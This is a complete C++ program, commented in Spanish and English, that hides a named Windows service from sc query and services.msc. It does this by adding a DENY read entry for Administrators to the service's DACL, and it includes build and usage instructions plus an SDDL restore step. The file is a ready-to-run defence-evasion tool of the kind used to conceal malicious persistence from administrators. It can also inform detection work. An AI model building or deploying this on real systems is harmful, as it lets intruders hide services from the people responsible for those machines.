// hide_service.cpp
// Oculta un servicio de Windows agregando un ACE de denegacion en su DACL.
// Hides a Windows service by adding a DENY ACE for Administrators on its DACL.
//
// El servicio desaparece de sc query y services.msc de forma inmediata.
// The service disappears from sc query and services.msc immediately.
//
// Compilar / Build:
//   cl hide_service.cpp /W4 /EHsc /link advapi32.lib
//
// Uso / Usage (requiere Admin / requires Admin):
//   hide_service.exe <NombreDelServicio / ServiceName>
//
// Restaurar / Restore:
//   sc.exe sdset <ServiceName> <SDDL impreso al ejecutar / printed on run>

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <aclapi.h>   // SetEntriesInAcl, EXPLICIT_ACCESS, etc.
#include <sddl.h>     // ConvertSecurityDescriptorToStringSecurityDescriptor
#include <stdio.h>

// Traduce un codigo de error Win32 a texto legible
// Translates a Win32 error code to a human-readable message
static void PrintError(const char* context, DWORD err = GetLastError()) {
    char msg[256];
    FormatMessageA(FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
                   nullptr, err, 0, msg, sizeof(msg), nullptr);
    fprintf(stderr, "[ERROR] %s: %s (0x%08X)\n", context, msg, err);
}

int main(int argc, char* argv[]) {

    if (argc < 2) {
        fprintf(stderr, "Uso/Usage: hide_service.exe <ServiceName>\n");
        return 1;
    }

    const char* serviceName = argv[1];

    // ── Abre el SCM y el servicio objetivo
    // ── Open the SCM and the target service
    SC_HANDLE hScm = OpenSCManagerA(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!hScm) { PrintError("OpenSCManager"); return 1; }

    SC_HANDLE hSvc = OpenServiceA(hScm, serviceName, SERVICE_ALL_ACCESS);
    if (!hSvc) {
        PrintError("OpenService");
        CloseServiceHandle(hScm);
        return 1;
    }

    printf("[*] Servicio abierto / Service opened: '%s'\n", serviceName);

    // ── Consulta el security descriptor actual del servicio (solo DACL)
    // ── Query the current security descriptor of the service (DACL only)
    // Primera llamada con buffer null para obtener el tamano necesario
    // First call with null buffer to get the required size
    DWORD sdSize = 0;
    QueryServiceObjectSecurity(hSvc, DACL_SECURITY_INFORMATION, nullptr, 0, &sdSize);

    PSECURITY_DESCRIPTOR pSd = (PSECURITY_DESCRIPTOR)HeapAlloc(GetProcessHeap(), 0, sdSize);
    if (!pSd) { fprintf(stderr, "[ERROR] HeapAlloc\n"); return 1; }

    if (!QueryServiceObjectSecurity(hSvc, DACL_SECURITY_INFORMATION, pSd, sdSize, &sdSize)) {
        PrintError("QueryServiceObjectSecurity");
        return 1;
    }

    // Imprime el SDDL original — guardalo para restaurar el servicio despues
    // Prints the original SDDL — save it to restore the service later
    LPSTR sddlStr = nullptr;
    if (ConvertSecurityDescriptorToStringSecurityDescriptorA(
            pSd, SDDL_REVISION_1, DACL_SECURITY_INFORMATION, &sddlStr, nullptr)) {
        printf("[*] SDDL actual/current: %s\n", sddlStr);
        LocalFree(sddlStr);
    }

    // ── Crea el SID del grupo Administradores (identidad a quien denegar)
    // ── Build the Administrators SID (identity to be denied)
    BYTE  adminSidBuf[SECURITY_MAX_SID_SIZE];
    DWORD adminSidSize = sizeof(adminSidBuf);
    PSID  pAdminSid    = (PSID)adminSidBuf;

    if (!CreateWellKnownSid(WinBuiltinAdministratorsSid, nullptr, pAdminSid, &adminSidSize)) {
        PrintError("CreateWellKnownSid");
        return 1;
    }

    // ── Extrae la DACL existente del security descriptor
    // ── Extract the existing DACL from the security descriptor
    BOOL daclPresent = FALSE, daclDefaulted = FALSE;
    PACL pOldDacl    = nullptr;

    if (!GetSecurityDescriptorDacl(pSd, &daclPresent, &pOldDacl, &daclDefaulted)) {
        PrintError("GetSecurityDescriptorDacl");
        return 1;
    }

    // ── Construye una nueva DACL = entradas anteriores + DENY GENERIC_READ para Administradores
    // ── Build a new DACL = old entries + DENY GENERIC_READ for Administrators
    // SetEntriesInAcl alloca una ACL nueva con espacio suficiente para la entrada adicional
    // SetEntriesInAcl allocates a fresh ACL with enough room for the new entry
    EXPLICIT_ACCESS_A ea    = {};
    ea.grfAccessPermissions = GENERIC_READ;    // derecho a denegar / right to deny
    ea.grfAccessMode        = DENY_ACCESS;     // tipo denegacion / deny entry
    ea.grfInheritance       = NO_INHERITANCE;
    ea.Trustee.TrusteeForm  = TRUSTEE_IS_SID;
    ea.Trustee.TrusteeType  = TRUSTEE_IS_GROUP;
    ea.Trustee.ptstrName    = (LPSTR)pAdminSid;

    PACL  pNewDacl = nullptr;
    DWORD err      = SetEntriesInAclA(1, &ea, pOldDacl, &pNewDacl);
    if (err != ERROR_SUCCESS) { PrintError("SetEntriesInAcl", err); return 1; }

    printf("[*] Nueva DACL construida / New DACL built\n");

    // ── Convierte el security descriptor de self-relative a absolute
    // ── Convert the security descriptor from self-relative to absolute format
    //
    // QueryServiceObjectSecurity devuelve un SD self-relative (offsets compactos)
    // QueryServiceObjectSecurity returns a self-relative SD (packed offsets)
    // SetSecurityDescriptorDacl requiere formato absolute (punteros reales)
    // SetSecurityDescriptorDacl requires absolute format (real pointers)
    // MakeAbsoluteSD se llama dos veces: primero para obtener tamanos, luego para convertir
    // MakeAbsoluteSD is called twice: first to get sizes, then to convert
    DWORD absSdSize   = 0, absOwnerSize = 0, absGroupSize = 0;
    DWORD absDaclSize = 0, absSaclSize  = 0;

    MakeAbsoluteSD(pSd, nullptr, &absSdSize,
                   nullptr, &absDaclSize,
                   nullptr, &absSaclSize,
                   nullptr, &absOwnerSize,
                   nullptr, &absGroupSize);

    PSECURITY_DESCRIPTOR pAbsSd   = (PSECURITY_DESCRIPTOR)HeapAlloc(GetProcessHeap(), 0, absSdSize);
    PACL pAbsDacl = (PACL)HeapAlloc(GetProcessHeap(), 0, absDaclSize  ? absDaclSize  : 1);
    PACL pAbsSacl = (PACL)HeapAlloc(GetProcessHeap(), 0, absSaclSize  ? absSaclSize  : 1);
    PSID pOwner   = (PSID)HeapAlloc(GetProcessHeap(), 0, absOwnerSize ? absOwnerSize : 1);
    PSID pGroup   = (PSID)HeapAlloc(GetProcessHeap(), 0, absGroupSize ? absGroupSize : 1);

    if (!pAbsSd || !pAbsDacl || !pAbsSacl || !pOwner || !pGroup) {
        fprintf(stderr, "[ERROR] HeapAlloc (absolute SD)\n");
        return 1;
    }

    if (!MakeAbsoluteSD(pSd, pAbsSd, &absSdSize,
                        pAbsDacl, &absDaclSize,
                        pAbsSacl, &absSaclSize,
                        pOwner,   &absOwnerSize,
                        pGroup,   &absGroupSize)) {
        PrintError("MakeAbsoluteSD");
        return 1;
    }

    // ── Inserta la nueva DACL en el SD absoluto y la aplica al servicio
    // ── Attach the new DACL to the absolute SD and apply it to the service
    if (!SetSecurityDescriptorDacl(pAbsSd, TRUE, pNewDacl, FALSE)) {
        PrintError("SetSecurityDescriptorDacl");
        return 1;
    }

    if (!SetServiceObjectSecurity(hSvc, DACL_SECURITY_INFORMATION, pAbsSd)) {
        PrintError("SetServiceObjectSecurity");
        return 1;
    }

    printf("[+] Listo / Done. '%s' oculto del SCM / hidden from SCM.\n", serviceName);
    printf("[+] Verificar / Verify:   sc.exe query %s\n", serviceName);
    printf("[!] Restaurar / Restore:  sc.exe sdset %s <SDDL impreso arriba / printed above>\n", serviceName);

    // ── Libera memoria allocada y cierra los handles
    // ── Free allocated memory and close handles
    LocalFree(pNewDacl);
    HeapFree(GetProcessHeap(), 0, pAbsSd);
    HeapFree(GetProcessHeap(), 0, pAbsDacl);
    HeapFree(GetProcessHeap(), 0, pAbsSacl);
    HeapFree(GetProcessHeap(), 0, pOwner);
    HeapFree(GetProcessHeap(), 0, pGroup);
    HeapFree(GetProcessHeap(), 0, pSd);
    CloseServiceHandle(hSvc);
    CloseServiceHandle(hScm);

    return 0;
}
